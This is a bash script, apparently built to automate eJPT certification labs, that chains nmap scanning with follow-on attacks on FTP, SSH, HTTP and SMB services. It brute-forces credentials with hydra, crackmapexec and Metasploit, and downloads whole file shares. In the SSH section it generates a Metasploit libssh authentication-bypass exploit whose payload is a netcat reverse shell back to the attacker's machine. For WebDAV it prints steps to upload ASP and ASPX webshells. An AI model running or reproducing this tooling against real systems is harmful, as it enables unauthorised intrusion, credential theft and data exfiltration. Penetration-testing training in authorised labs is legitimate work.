#!/usr/bin/env bash
set -euo pipefail

# === VARIABLES === #

# --- Fixed Variables --- #

FOLDER_ROOT="$HOME/eJPT"
GREEN=$'\033[0;32m'
RED=$'\033[0;31m'
YELLOW=$'\033[0;33m'
PURPLE=$'\033[0;35m'
CYAN=$'\033[0;36m'
ORANGE=$'\033[38;5;208m'
NC=$'\033[0m'

# === FUNCTIONS === #

# --- Initial Banner --- #

_print_banner()
{
  cat << EOF

  ${CYAN}███████╗${NC}     ${RED}██╗${NC}${YELLOW}██████╗ ${NC}${GREEN}████████╗${NC}
  ${CYAN}██╔════╝${NC}     ${RED}██║${NC}${YELLOW}██╔══██╗${NC}${GREEN}╚══██╔══╝${NC}
  ${CYAN}█████╗  ${NC}     ${RED}██║${NC}${YELLOW}██████╔╝${NC}${GREEN}   ██║   ${NC}
  ${CYAN}██╔══╝  ${NC}${RED}██${NC}   ${RED}██║${NC}${YELLOW}██╔═══╝ ${NC}${GREEN}   ██║   ${NC}
  ${CYAN}███████╗${NC}${RED}╚█████╔╝${NC}${YELLOW}██║${NC}${GREEN}        ██║   ${NC}
  ${CYAN}╚══════╝${NC} ${RED}╚════╝${NC} ${YELLOW}╚═╝${NC}${GREEN}        ╚═╝   ${NC}

       ${PURPLE}developed by foxploit${NC}

EOF
}

# --- Nmap Scanner --- #

nmap_port_scanner()
{
  # Target IP
  local target="${1:-}"
  # XML with ports info
  local xml="$FOLDER_ROOT/scans/nmap/port_scan.xml"
  # State, ports and open variable initialization.
  local state ports open=""

  # Create nmap work directory
  mkdir -p "$FOLDER_ROOT/scans/nmap"

  if [[ -s $xml ]]; then
    echo -e "${YELLOW}[*]${NC} Port scan XML already exists, skipping nmap and reusing it." >&2
  else
    echo -e "${CYAN}[*]${NC} ${PURPLE}Scanning ports on target machine...${NC}"
    nmap -Pn -T4 --min-rate 1000 -p- -v -oX "$xml" "$target" >/dev/null
  fi

  # XML Parser to obtain ports status from result
  for state in filtered closed open; do
    ports=$(xmllint --xpath "//port[state/@state='$state']/@portid" "$xml" 2>/dev/null \
            | grep -oP '\d+' | paste -sd, || true)
    [[ -z $ports ]] && continue

    echo -e "${CYAN} ├─ ${NC}${YELLOW}[$state]${NC} $ports" >&2
    [[ $state == open ]] && open=$ports
  done

  if [[ -z $open ]]; then
    echo -e "${RED}[*]${NC} No ports were found open. ${ORANGE}Check connection with the target.${NC}"
    return 0
  else
    echo -e "${CYAN}[*]${NC} ${GREEN}Open ports:${NC} $open"
    echo "$open" > "$FOLDER_ROOT/ports.ejpt"
  fi
}

# --- Nmap Service Scanner --- #

nmap_service_scanner()
{
  # Target IP
  local target="${1:-}"
  # XML with services version.
  local xml="$FOLDER_ROOT/scans/nmap/services_scan.xml"
  # Get ports from previous scanner, service versions parsed
  local ports versions
  ports="$(cat "$FOLDER_ROOT/ports.ejpt")"

  if [[ -s $xml ]]; then
    echo -e "${YELLOW}[*]${NC} Service scan XML already exists, skipping nmap and reusing it." >&2
  else
    echo -e "${CYAN}[*]${NC} ${PURPLE}Scanning services on target machine...${NC}"
    nmap -p "$ports" -T4 --min-rate 1000 -sV -oX "$xml" "$target" >/dev/null
  fi

  # XML Parser to obtain services version from results
  versions=$(xmllint --xpath '//port[state/@state="open"]/service[@product]' "$xml" 2>/dev/null \
              | grep -oP '<service [^>]*' \
              | sed -E 's/.*product="([^"]*)"(.*version="([^"]*)")?.*/\1 \3/; s/ +$//' \
              | sort -u || true)

  if [[ -z $versions ]]; then
    echo -e "${RED}[*]${NC} No service versions were found."
    return 0
  else
    echo -e "${GREEN}[*]${NC} Services detected:" >&2
    while IFS= read -r line; do
      echo -e "${CYAN} │ ${NC}${YELLOW}$line${NC}" >&2
    done <<<"$versions"
  fi

  echo "$versions" > "$FOLDER_ROOT/services_versions.ejpt"
}

# --- Script Bank Per Port for Port & Service Scan --- #

declare -A SCRIPTS_PER_PORT=()

declare -A SCRIPTS_PER_SERVICE=(
  [ftp]="ftp-anon,ftp-bounce,ftp-syst,ftp-vsftpd-backdoor,ftp-proftpd-backdoor,ftp-vuln-cve2010-4221"
  [ssh]="ssh2-enum-algos,ssh-auth-methods,ssh-hostkey"
  [telnet]="telnet-encryption,telnet-ntlm-info"
  [smtp]="smtp-commands,smtp-enum-users,smtp-open-relay,smtp-vuln-cve2010-4344,smtp-vuln-cve2011-1720,smtp-vuln-cve2011-1764"
  [domain]="dns-zone-transfer,dns-brute,dns-nsid,dns-recursion"
  [http]="http-title,http-headers,http-methods,http-enum,http-robots.txt,http-server-header,http-waf-detect,http-git,http-shellshock,http-vuln-cve2017-5638,http-webdav-scan,http-wordpress-enum,http-trace"
  [https]="http-title,http-headers,http-methods,http-enum,http-robots.txt,http-server-header,http-waf-detect,http-git,http-shellshock,http-vuln-cve2017-5638,http-webdav-scan,http-wordpress-enum,http-trace"
  [microsoft-ds]="smb-os-discovery,smb-protocols,smb-security-mode,smb-enum-*,smb-vuln-*,smb-double-pulsar-backdoor"
  [netbios-ssn]="smb-os-discovery,smb-protocols,smb-security-mode,smb-enum-*,smb-vuln-*,smb-double-pulsar-backdoor"
  [snmp]="snmp-sysdescr,snmp-info,snmp-processes,snmp-netstat,snmp-win32-users,snmp-win32-shares,snmp-win32-software"
  [ms-sql-s]="ms-sql-info,ms-sql-empty-password,ms-sql-config,ms-sql-tables"
  [oracle]="oracle-sid-brute,oracle-tns-version"
  [mysql]="mysql-info,mysql-empty-password,mysql-enum,mysql-users,mysql-databases,mysql-variables,mysql-vuln-cve2012-2122"
  [ms-wbt-server]="rdp-enum-encryption,rdp-ntlm-info,rdp-vuln-ms12-020"
  [postgresql]="pgsql-brute"
  [vnc]="vnc-info,realvnc-auth-bypass"
)

nmap_script_per_service_scan()
{
  # Target IP
  local target="${1:-}"
  # XML with services info from previous scanner
  local services_xml="$FOLDER_ROOT/scans/nmap/services_scan.xml"
  # Individual port, service, scripts and output xml
  local port service scripts xml

  echo -e "${CYAN}[*]${NC} ${PURPLE}Scanning each port with nmap scripts on target machine...${NC}"

  # XML Parser to obtain port:service pairs from the service scan
  while IFS=: read -r port service; do
    # Try to match by service name first, fallback to port number
    scripts="${SCRIPTS_PER_SERVICE[$service]:-${SCRIPTS_PER_PORT[$port]:-}}"

    if [[ -z $scripts ]]; then
      echo -e "${CYAN} ├─ ${NC}${ORANGE}[$port/$service]${NC} No scripts were asigned."
      continue
    fi

    xml="$FOLDER_ROOT/scans/nmap/script_${port}.xml"

    if [[ -s $xml ]]; then
      echo -e "${CYAN} ├─ ${NC}${YELLOW}[Port $port - $service]${NC} XML already exists, skipping."
      continue
    fi

    echo -e "${CYAN} ├─ ${NC}${ORANGE}[Port $port - $service]${NC} Launching: $scripts"
    echo -e "${CYAN} ├───────────────────── ${NC}"

    nmap -p "$port" --script "$scripts" -T4 --min-rate 1000 -oX "$xml" "$target" \
      | sed "s/^/ ${CYAN}│${NC} /"

    echo -e "${CYAN} ├───────────────────── ${NC}"
  done < <(xmllint --xpath '//port[state/@state="open"]' "$services_xml" 2>/dev/null \
            | grep -oP 'portid="\K\d+|(?<=service name=")[^"]*' \
            | paste -d: - -)

  echo -e "${GREEN}[*]${NC} Script scan completado."
}

# === DEFAULT VARIABLES === #

CREDS=""
BRUTE_FORCE=0
TARGET=""

ftp_scan()
{
  # Target IP
  local target="${1:-}"
  # XML with services from previous scans result
  local services_xml="$FOLDER_ROOT/scans/nmap/services_scan.xml"
  # FTP port, script output, and loot directory
  local port ftp_anon_output loot_dir

  # Get FTP port from the service scan
  port=$(xmllint --xpath '//port[state/@state="open"][service/@name="ftp"]/@portid' "$services_xml" 2>/dev/null \
          | grep -oP '\d+' || true)

  if [[ -z $port ]]; then
    echo -e "${RED}[*]${NC} No FTP service detected."
    return 0
  fi

  loot_dir="$FOLDER_ROOT/loot/ftp"

  # Check if FTP anonymous login is available
  ftp_anon_output=$(xmllint --xpath '//script[@id="ftp-anon"]/@output' "$FOLDER_ROOT/scans/nmap/script_${port}.xml" 2>/dev/null || true)

  if [[ $ftp_anon_output == *"Anonymous FTP login allowed"* ]]; then
    echo -e "${GREEN}[*]${NC} FTP Anonymous login is available."

    # Download all FTP files recursively
    mkdir -p "$loot_dir"
    (cd "$loot_dir" && wget -q -m --no-passive ftp://anonymous:anonymous@"$target":"$port")

    local files count=0
    echo -e "${CYAN}[*]${NC} ${ORANGE}Loot downloaded:${NC}"

    while IFS= read -r f; do
      (( ++count ))
      echo -e "${CYAN} ├─ ${NC}${ORANGE}${f#$loot_dir/}${NC}"
      sed "s/^/ ${CYAN}│   ${NC}/" "$f"
    done < <(find "$loot_dir" -type f ! -name ".listing")

    echo -e "${GREEN}[*]${NC} Total files: $count"

  else
    echo -e "${RED}[*]${NC} FTP Anonymous login not available."

    if (( BRUTE_FORCE )); then
      echo -e "${CYAN}[*]${NC} Bruteforce mode was selected."

      if [[ -z $CREDS ]]; then
        echo -e "${CYAN}[*]${NC} Initiating bruteforce without credentials."
        hydra -L /usr/share/metasploit-framework/data/wordlists/unix_users.txt -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt ftp://$target:$port

      elif [[ $CREDS != *:* ]]; then
        local user=$CREDS
        echo -e "${YELLOW}[*]${NC} Username known ($user), cracking password..." >&2
        hydra -l $user -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt ftp://$target:$port

      else
        local user=${CREDS%%:*}
        local pass=${CREDS#*:}

        if [[ -z $user && -z $pass ]]; then
          echo -e "${RED}[-]${NC} --creds is empty on both sides of ':'" >&2
          return 1
        elif [[ -z $user ]]; then
          echo -e "${YELLOW}[*]${NC} Password known, cracking username..." >&2
          hydra -L /usr/share/metasploit-framework/data/wordlists/unix_users.txt -p $pass ftp://$target:$port
        elif [[ -z $pass ]]; then
          echo -e "${YELLOW}[*]${NC} Username known ($user), cracking password..." >&2
          hydra -l $user -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt ftp://$target:$port
        else
          echo -e "${GREEN}[*]${NC} Full credentials: $user:$pass" >&2
          output=$(crackmapexec ftp $target -u $user -p $pass)
          if [[ $output == *"[+]"* ]]; then
            echo -e "${GREEN}[*]${NC} Valid FTP credentials found: $user:$pass"
            return 0
          else
            echo -e "${RED}[*]${NC} Invalid credentials: $user:$pass"
          fi
        fi
      fi
    fi
  fi
}

ssh_scan()
{
  # Target IP
  local target="${1:-}"
  # XML with services from previous scans result
  local services_xml="$FOLDER_ROOT/scans/nmap/services_scan.xml"
  # SSH port
  local port

  # Get SSH port from the service scan
  port=$(xmllint --xpath '//port[state/@state="open"][service/@name="ssh"]/@portid' "$services_xml" 2>/dev/null \
          | grep -oP '\d+' || true)

  if [[ -z $port ]]; then
    echo -e "${RED}[*]${NC} No SSH service detected."
    return 0
  fi

  if grep -q 'libssh' "$services_xml"; then
    echo -e "${CYAN}[*]${NC} libssh detected."

    # Get target ip for exploit
    local _target_ip="$target"

    # Get target ip network interface
    local _iface
    _iface="$(ip route get "$_target_ip" 2>/dev/null \
      | awk '{for(i=1;i<=NF;i++) if ($i=="dev") print $(i+1)}')"

    # Get lhost for metasploit reverse shell
    local _lhost
    _lhost="$(ip -4 addr show "$_iface" | awk '/inet /{print $2}' | cut -d/ -f1)"

    # Create rev shell exploit resource file for metasploit
    local _rev_shell_exploit="/tmp/libssh_rev_shell"
    cat > "$_rev_shell_exploit" <<EOF
use scanner/ssh/libssh_auth_bypass
set RHOSTS $_target_ip
set RPORT $port
set ACTION EXECUTE
set CMD 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc $_lhost 9001 >/tmp/f'
set LHOST $_lhost
run
EOF

    echo -e "${YELLOW}[*]${NC} Run the following command with a netcat listener on port 9001: msfconsole -q -r $_rev_shell_exploit"
  fi

  if (( BRUTE_FORCE )); then
    echo -e "${CYAN}[*]${NC} Bruteforce mode was selected."

    if [[ -z $CREDS ]]; then
      echo -e "${CYAN}[*]${NC} Initiating bruteforce without credentials."
      hydra -L /usr/share/metasploit-framework/data/wordlists/unix_users.txt \
            -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
            "ssh://${target}:${port}"

    elif [[ $CREDS != *:* ]]; then
      local user=$CREDS
      echo -e "${YELLOW}[*]${NC} Username known ($user), cracking password..." >&2
      hydra -l "$user" \
            -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
            "ssh://${target}:${port}"

    else
      local user=${CREDS%%:*}
      local pass=${CREDS#*:}

      if [[ -z $user && -z $pass ]]; then
        echo -e "${RED}[-]${NC} --creds is empty on both sides of ':'" >&2
        return 1
      elif [[ -z $user ]]; then
        echo -e "${YELLOW}[*]${NC} Password known, cracking username..." >&2
        hydra -L /usr/share/metasploit-framework/data/wordlists/unix_users.txt \
              -p "$pass" \
              "ssh://${target}:${port}"
      elif [[ -z $pass ]]; then
        echo -e "${YELLOW}[*]${NC} Username known ($user), cracking password..." >&2
        hydra -l "$user" \
              -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt \
              "ssh://${target}:${port}"
      else
        echo -e "${GREEN}[*]${NC} Full credentials: $user:$pass" >&2
        output=$(crackmapexec ssh "$target" -u "$user" -p "$pass" --port "$port" 2>&1)
        if [[ $output == *"[+]"* ]]; then
          echo -e "${GREEN}[*]${NC} Valid SSH credentials found: $user:$pass"
          return 0
        else
          echo -e "${RED}[*]${NC} Invalid credentials: $user:$pass"
        fi
      fi
    fi
  fi
}

scan_http()
{
  # Target IP
  local target="${1:-}"
  # XML with services from previous scans result
  local services_xml="$FOLDER_ROOT/scans/nmap/services_scan.xml"
  # HTTP(S) ports, per-port script xml, outputs, loot dir
  local ports port script_xml wordpress_output webdav_output

  # Get all http/https ports from the service scan
  ports=$(xmllint --xpath '//port[state/@state="open"][service/@name="http" or service/@name="https"]/@portid' "$services_xml" 2>/dev/null \
            | grep -oP '\d+' || true)

  if [[ -z $ports ]]; then
    echo -e "${RED}[*]${NC} No HTTP(S) service detected."
    return 0
  fi

  while IFS= read -r port; do
    echo -e "${CYAN}[*]${NC} ${PURPLE}Analizando HTTP en puerto $port...${NC}"

    echo -e "${CYAN}[*]${NC} Initiating HTTP FUZZ."
    ffuf -u "http://$target:$port/FUZZ" -w /usr/share/seclists/Discovery/Web-Content/common.txt -c

    script_xml="$FOLDER_ROOT/scans/nmap/script_${port}.xml"

    # --- Detección WordPress --- #
    wordpress_output=$(xmllint --xpath '//script[@id="http-wordpress-enum" or @id="http-generator"]/@output' "$script_xml" 2>/dev/null || true)

    if [[ $wordpress_output == *"WordPress"* || $wordpress_output == *"wp-"* ]]; then
      echo -e "${GREEN}[*]${NC} WordPress detectado en puerto $port. Lanzando wpscan..."
      local loot_dir="$FOLDER_ROOT/loot/wordpress_${port}"
      mkdir -p "$loot_dir"
      wpscan --url "http://$target:$port" \
             --enumerate ap,at,cb,dbe,u \
             --random-user-agent \
             -o "$loot_dir/wpscan.txt"
    else
      echo -e "${RED}[*]${NC} WordPress no detectado en puerto $port."
    fi

    # --- Detección WebDAV --- #
    webdav_output=$(xmllint --xpath '//script[@id="http-webdav-scan"]/@output' "$script_xml" 2>/dev/null || true)

    if [[ -n $webdav_output && $webdav_output != *"ERROR"* ]]; then
      echo -e "${GREEN}[*]${NC} WebDAV detectado en puerto $port."
      echo -e "${YELLOW}[*]${NC} Conéctate con: ${CYAN}cadaver http://$target:$port/${NC}"
      echo -e "${YELLOW}[*]${NC} Una vez dentro, sube la webshell según el stack detectado:"
      echo -e "${CYAN} ├─ ${NC}ASP:   ${ORANGE}put /usr/share/webshells/asp/webshell.asp${NC}"
      echo -e "${CYAN} ├─ ${NC}ASPX:  ${ORANGE}put /usr/share/webshells/aspx/cmdasp.aspx${NC}"
      echo -e "${CYAN} └─ ${NC}Luego accede vía navegador a http://$target:$port/webshell.asp (o cmdasp.aspx) para ejecutar comandos."
    else
      echo -e "${RED}[*]${NC} WebDAV no detectado en puerto $port."
    fi

  done <<< "$ports"
}

scan_smb()
{
  # Target IP
  local target="${1:-}"
  # XML with services from previous scans result
  local services_xml="$FOLDER_ROOT/scans/nmap/services_scan.xml"
  # Port, loot dir, outputs
  local port loot_dir anon_output readable_shares users_file dict
  local user pass found_creds=""

  # Get SMB port from the service scan (prefer 445)
  port=$(xmllint --xpath '//port[state/@state="open"][service/@name="microsoft-ds" or service/@name="netbios-ssn"]/@portid' "$services_xml" 2>/dev/null \
          | grep -oP '\d+' | sort -un || true)

  if [[ -z $port ]]; then
    echo -e "${RED}[*]${NC} No SMB service detected."
    return 0
  fi

  grep -qx 445 <<< "$port" && port=445 || port=$(head -1 <<< "$port")

  loot_dir="$FOLDER_ROOT/loot/smb"
  mkdir -p "$loot_dir"

  # --- Anonymous enumeration (always runs) --- #
  echo -e "${CYAN}[*]${NC} ${PURPLE}Enumerating SMB as anonymous...${NC}"

  anon_output=$(crackmapexec smb "$target" -u "" -p "" --shares 2>&1)
  echo "$anon_output" > "$loot_dir/cme_anon_shares.txt"
  echo "$anon_output" | sed "s/^/ ${CYAN}│ ${NC}/"

  echo -e "${CYAN}[*]${NC} Launching enum4linux -a..."
  enum4linux -a "$target" > "$loot_dir/enum4linux.txt" 2>&1
  echo -e "${GREEN}[*]${NC} enum4linux output saved to $loot_dir/enum4linux.txt"

  readable_shares=$(echo "$anon_output" | grep -oP '^\S+\s+\K[\w$]+(?=\s+READ)' || true)

  if [[ -n $readable_shares ]]; then
    echo -e "${GREEN}[+]${NC} Shares accessible anonymously:"
    while IFS= read -r share; do
      [[ -z $share ]] && continue
      echo -e "${CYAN} ├─ ${NC}${ORANGE}$share${NC}"
      smbclient -N "//$target/$share" -c 'recurse ON; prompt OFF; ls' \
        > "$loot_dir/anon_${share}_listing.txt" 2>&1
    done <<< "$readable_shares"
    echo -e "${CYAN}[*]${NC} Listings saved to ${loot_dir}/anon_<share>_listing.txt"
  else
    echo -e "${RED}[*]${NC} No shares accessible anonymously."
  fi

  # --- User enumeration via Metasploit (always runs) --- #
  echo -e "${CYAN}[*]${NC} ${PURPLE}Enumerating users with smb_enumusers...${NC}"
  users_file="$loot_dir/users.txt"

  msfconsole -q -x "
    use auxiliary/scanner/smb/smb_enumusers;
    set RHOSTS $target;
    set RPORT $port;
    run;
    exit" > "$loot_dir/smb_enumusers.txt" 2>&1

  grep -oP 'Users found: \K.*' "$loot_dir/smb_enumusers.txt" \
    | tr -d '[]' | tr ',' '\n' | sed 's/^ *//;s/ *$//' | grep -v '^$' > "$users_file" || true

  if [[ -s $users_file ]]; then
    echo -e "${GREEN}[+]${NC} Users enumerated:"
    sed "s/^/ ${CYAN}│ ${NC}/" "$users_file"
  else
    echo -e "${RED}[*]${NC} No users were enumerated."
  fi

  # --- Bruteforce block (mirrors ftp_scan/ssh_scan structure) --- #
  if (( BRUTE_FORCE )); then
    echo -e "${CYAN}[*]${NC} Bruteforce mode was selected."

    # Share name bruteforce
    echo -e "${CYAN}[*]${NC} ${PURPLE}Fuzzing share names...${NC}"

    dict="${SHARE_WORDLIST:-/usr/share/seclists/Discovery/SMB/share-names.txt}"
    if [[ ! -f $dict ]]; then
      echo -e "${YELLOW}[*]${NC} Wordlist $dict not found, using a basic list."
      dict="/tmp/smb_common_shares.txt"
      printf '%s\n' ADMIN\$ C\$ IPC\$ print\$ users home shared backup data public www web files docs tmp software > "$dict"
    fi

    while read -r s; do
      [[ -z $s ]] && continue
      out=$(smbclient -N "//$target/$s" -c 'ls' 2>&1)
      if echo "$out" | grep -q 'NT_STATUS_BAD_NETWORK_NAME'; then
        echo -e "${RED}[-]${NC} $s"
      else
        echo -e "${GREEN}[+]${NC} $s"
      fi
    done < "$dict"

    # Credential bruteforce
    if [[ -z $CREDS ]]; then
      echo -e "${CYAN}[*]${NC} Initiating bruteforce without credentials."

      local user_wordlists=(
        "$users_file"
        /usr/share/metasploit-framework/data/wordlists/unix_users.txt
        /usr/share/metasploit-framework/data/wordlists/common_users.txt
      )

      for ul in "${user_wordlists[@]}"; do
        [[ -s $ul ]] || continue
        [[ -n $found_creds ]] && break
        echo -e "${CYAN}[*]${NC} Trying user wordlist: ${ORANGE}$ul${NC}"

        out=$(msfconsole -q -x "
          use auxiliary/scanner/smb/smb_login;
          set RHOSTS $target;
          set RPORT $port;
          set USER_FILE $ul;
          set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt;
          set STOP_ON_SUCCESS true;
          set CreateSession true;
          run;
          exit" 2>&1)

        echo "$out" >> "$loot_dir/smb_login.txt"

        if echo "$out" | grep -q 'Success:'; then
          found_creds=$(echo "$out" | grep -oP "Success: '\K[^']*(?=')" | head -1)
          echo -e "${GREEN}[+]${NC} Valid SMB credentials found: $found_creds"
        fi
      done

      [[ -z $found_creds ]] && echo -e "${RED}[*]${NC} No valid credentials found."

    elif [[ $CREDS != *:* ]]; then
      user=$CREDS
      echo -e "${YELLOW}[*]${NC} Username known ($user), cracking password..." >&2
      echo "$user" > "$loot_dir/single_user.txt"

      out=$(msfconsole -q -x "
        use auxiliary/scanner/smb/smb_login;
        set RHOSTS $target;
        set RPORT $port;
        set USER_FILE $loot_dir/single_user.txt;
        set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt;
        set STOP_ON_SUCCESS true;
        set CreateSession true;
        run;
        exit" 2>&1)

      echo "$out" > "$loot_dir/smb_login.txt"

      if echo "$out" | grep -q 'Success:'; then
        found_creds=$(echo "$out" | grep -oP "Success: '\K[^']*(?=')" | head -1)
        echo -e "${GREEN}[+]${NC} Valid SMB credentials found: $found_creds"
      fi

    else
      user=${CREDS%%:*}
      pass=${CREDS#*:}

      if [[ -z $user && -z $pass ]]; then
        echo -e "${RED}[-]${NC} --creds is empty on both sides of ':'" >&2
        return 1
      elif [[ -z $user ]]; then
        echo -e "${YELLOW}[*]${NC} Password known, cracking username..." >&2
        out=$(crackmapexec smb "$target" -u "$users_file" -p "$pass" 2>&1)
        echo "$out" > "$loot_dir/cme_pass_bruteforce.txt"
        if [[ $out == *"[+]"* ]]; then
          user=$(echo "$out" | grep -oP '\[\+\]\s+\S+\s+\K\S+(?=:)' | head -1)
          found_creds="$user:$pass"
          echo -e "${GREEN}[+]${NC} Username found: $found_creds"
        fi
      elif [[ -z $pass ]]; then
        echo -e "${YELLOW}[*]${NC} Username known ($user), cracking password..." >&2
        echo "$user" > "$loot_dir/single_user.txt"

        out=$(msfconsole -q -x "
          use auxiliary/scanner/smb/smb_login;
          set RHOSTS $target;
          set RPORT $port;
          set USER_FILE $loot_dir/single_user.txt;
          set PASS_FILE /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt;
          set STOP_ON_SUCCESS true;
          set CreateSession true;
          run;
          exit" 2>&1)

        echo "$out" > "$loot_dir/smb_login.txt"

        if echo "$out" | grep -q 'Success:'; then
          found_creds=$(echo "$out" | grep -oP "Success: '\K[^']*(?=')" | head -1)
          echo -e "${GREEN}[+]${NC} Valid SMB credentials found: $found_creds"
        fi
      else
        echo -e "${GREEN}[*]${NC} Full credentials: $user:$pass" >&2
        out=$(crackmapexec smb "$target" -u "$user" -p "$pass" 2>&1)
        if [[ $out == *"[+]"* ]]; then
          echo -e "${GREEN}[*]${NC} Valid SMB credentials found: $user:$pass"
          found_creds="$user:$pass"
        else
          echo -e "${RED}[*]${NC} Invalid credentials: $user:$pass"
        fi
      fi
    fi

    # --- Authenticated enumeration with smbmap (only reached via bruteforce) --- #
    if [[ -n $found_creds ]]; then
      user=${found_creds%%:*}
      pass=${found_creds#*:}

      echo -e "${CYAN}[*]${NC} ${PURPLE}Enumerating shares with smbmap using $user:$pass...${NC}"
      smbmap -u "$user" -p "$pass" -H "$target" | tee "$loot_dir/smbmap_shares.txt"

      local accessible_shares
      accessible_shares=$(grep -oP '^\s*\K[\w$]+(?=\s+(READ|WRITE))' "$loot_dir/smbmap_shares.txt" || true)

      if [[ -n $accessible_shares ]]; then
        while IFS= read -r share; do
          [[ -z $share ]] && continue
          echo -e "${CYAN} ├─ ${NC}${ORANGE}$share${NC}: recursive listing"
          smbmap -u "$user" -p "$pass" -H "$target" -R "$share" \
            > "$loot_dir/smbmap_${share}_recursive.txt" 2>&1

          echo -e "${CYAN} ├─ ${NC}${ORANGE}$share${NC}: downloading full content"
          mkdir -p "$loot_dir/dump_${share}"
          (cd "$loot_dir/dump_${share}" && smbmap -u "$user" -p "$pass" -H "$target" -R "$share" --download "${share}/*")
        done <<< "$accessible_shares"
      else
        echo -e "${RED}[*]${NC} No readable/writable shares found with smbmap."
      fi
    else
      echo -e "${RED}[*]${NC} No credentials available, skipping smbmap enumeration."
    fi
  fi

  echo -e "${GREEN}[*]${NC} SMB scan completed."
}

# --- Help --- #

tool_help()
{
  cat <<EOF
Usage: ${0##*/} scan <target> [options]
       ${0##*/} scan [options] <target>

Options:
  --creds <user[:pass]>   Known credentials (user, pass, or user:pass)
  --brute-force           Enable bruteforce on services without valid creds
  --verbose               Enable verbose (debug) output
  -h, --help              Show this help

Examples:
  ${0##*/} scan 192.168.1.10
  ${0##*/} scan 192.168.1.10 --brute-force
  ${0##*/} scan --creds admin:admin123 192.168.1.10
  ${0##*/} scan 192.168.1.10 --creds admin --brute-force
EOF
}

# --- Main Scan Flow --- #

scan_target()
{
  local VERBOSE=0

  while [[ $# -gt 0 ]]; do
    case $1 in
      --creds=*)      CREDS=${1#*=}; shift ;;
      --creds)        CREDS=${2:?--creds requires a value}; shift 2 ;;
      --brute-force)  BRUTE_FORCE=1; shift ;;
      --verbose)      VERBOSE=1; shift ;;
      -h|--help)      tool_help; return 0 ;;
      --)             shift; break ;;
      --*)            echo -e "${RED}[-]${NC} Unknown option: $1" >&2; tool_help; return 1 ;;
      *)
        if [[ -z $TARGET ]]; then
          TARGET=$1
        else
          echo -e "${RED}[-]${NC} Unexpected argument: $1" >&2; tool_help; return 1
        fi
        shift
        ;;
    esac
  done

  if [[ -z $TARGET ]]; then
    echo -e "${RED}[-]${NC} Missing target IP." >&2
    tool_help
    return 1
  fi

  (( VERBOSE )) && set -x

  mkdir -p "$FOLDER_ROOT"

  nmap_port_scanner "$TARGET"

  if [[ ! -s "$FOLDER_ROOT/ports.ejpt" ]]; then
    echo -e "${RED}[-]${NC} No open ports to continue the scan." >&2
    return 0
  fi

  nmap_service_scanner "$TARGET"
  nmap_script_per_service_scan "$TARGET"
  ftp_scan "$TARGET"
  ssh_scan "$TARGET"
  scan_http "$TARGET"
  scan_smb "$TARGET"

  (( VERBOSE )) && set +x

  echo -e "${GREEN}[*]${NC} Scan completed for ${PURPLE}$TARGET${NC}."
}

# --- Entry Point --- #

main()
{
  _print_banner

  local cmd="${1:-help}"
  (( $# > 0 )) && shift

  case "$cmd" in
    scan) scan_target "$@" ;;
    help) tool_help ;;
    *) echo -e "${RED}[*]${NC} Unknown command: $cmd" >&2; tool_help; return 1 ;;
  esac
}

main "$@"
